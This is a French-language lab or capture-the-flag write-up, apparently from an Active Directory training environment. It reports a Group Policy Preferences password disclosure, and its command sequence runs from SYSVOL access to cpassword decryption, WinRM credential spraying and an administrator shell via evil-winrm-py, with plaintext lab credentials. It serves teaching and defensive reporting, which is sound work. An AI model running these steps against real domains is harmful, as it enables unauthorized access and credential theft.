---
subtitle: Reversable encryption
Type of vulnerabilities: Password disclosure of GPP, T1552.006 – Group Policy Preferences
author: Menoret Titouan, Hamet Hugo
---
## Executive Summary

Un fichier stocké dans SYSVOL contenait un mot de passe chiffré avec la clé AES statique publiée par Microsoft. Ce mot de passe a été déchiffré hors-ligne en quelques secondes, donnant un accès administrateur sur une machine du domaine.

## Investigation & Technical Analysis

### Technical Incident Overview

Découverte et déchiffrement d'un `cpassword` stocké dans un fichier `Groups.xml`, accessible via le partage `SYSVOL`.

### Scope & Methodology

> **Prérequis :**  
> -> Utilisateur `g.clooney:CoffeeMug!1` ([Dangerous services](Dangerous%20services.md))  
> -> DC situé sur `10.42.0.42`

Outils utilisés : `smbclient`, `gpp-decrypt.py`, `nxc winrm`, `evil-winrm-py`.

### Attack Chain & Detailed Findings

Connexion au partage `SYSVOL` avec les identifiants de `g.clooney` :

```
smbclient //10.42.0.42/SYSVOL -U g.clooney%'CoffeeMug!1'
```

En naviguant dans le volume, on repère un fichier `Groups.xml` dans les préférences de groupe de la machine `6AC1786C` :

```
dir HOUNDLABS.EPI\Policies\
dir HOUNDLABS.EPI\Policies\{6AC1786C-016F-11D2-945F-00C04fB984F9}\MACHINE\Preferences\Groups\
```

Récupération du fichier :

```
get HOUNDLABS.EPI\Policies\{6AC1786C-016F-11D2-945F-00C04fB984F9}\MACHINE\Preferences\Groups\Groups.xml
```

Le fichier contient un `cpassword` chiffré associé au compte `r.singh` :

```xml
<Properties
    userName="r.singh"
    cpassword="Srj9EoSKts/dL7kTjG3pRyxhLvgHR/BibBSdHNIyA60="/>
...
```

Group Policy Preferences [T1552.006](https://attack.mitre.org/techniques/T1552/006/)

Déchiffrement avec 🛠️ `gpp-decrypt.py` :

```
gpp-decrypt.py -f Groups.xml
```

On récupère les identifiants de l'utilisateur : 🔑 `r.singh:Th1s_Is_S3cur3_bEc4uS3_AES`

Scan avec 🛠️ `nxc winrm` pour tenter une authentification sur les différentes machines du réseau :

```
nxc winrm 10.42.0.0/24 -u r.singh -p 'Th1s_Is_S3cur3_bEc4uS3_AES'
```

→ On trouve un accès administrateur sur `PROCYON` (`10.42.0.106`)

Avec 🛠️ **evil-winrm-py**, on accède au shell de la machine où l'authentification a fonctionné :

```
evil-winrm-py --ip 10.42.0.106 -u r.singh -p 'Th1s_Is_S3cur3_bEc4uS3_AES'
```

✅ Une fois arrivé sur la machine (dans le dossier `Documents` de `r.singh`), on trouve le flag en se baladant dans l'architecture de fichiers :

```
gc C:\Users\r.singh\Desktop\flag12.txt
```

### Root Cause Analysis

Le fichier `Groups.xml`, déployé via une Group Policy Preference, stockait un mot de passe (`cpassword`) chiffré avec la clé AES microsoft. Ce fichier est accessible en lecture à tout utilisateur authentifié via le partage `SYSVOL`, rendant le déchiffrement trivial et immédiat.

### Indicators of Compromise

- Compte utilisé pour l'accès : `g.clooney`
- Compte compromis : `r.singh`
- Fichier : `Groups.xml` (GPO `{6AC1786C-016F-11D2-945F-00C04fB984F9}`)
- Hôte compromis : `PROCYON` (10.42.0.106)

## Impact Analysis

CVSS estimé : critical (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H) 9.9 — déchiffrement (clé microsoft publique), accès admin direct sans crack de mot de passe.

## Remediation & Recommendations

- Supprimer les fichiers du type `Groups.xml`/GPP contenant un `cpassword` dans un accès de partage de document nottament.

## Appendices

Pour les commandes complètes et le XML du `Groups.xml` : voir blocs ci-dessus.
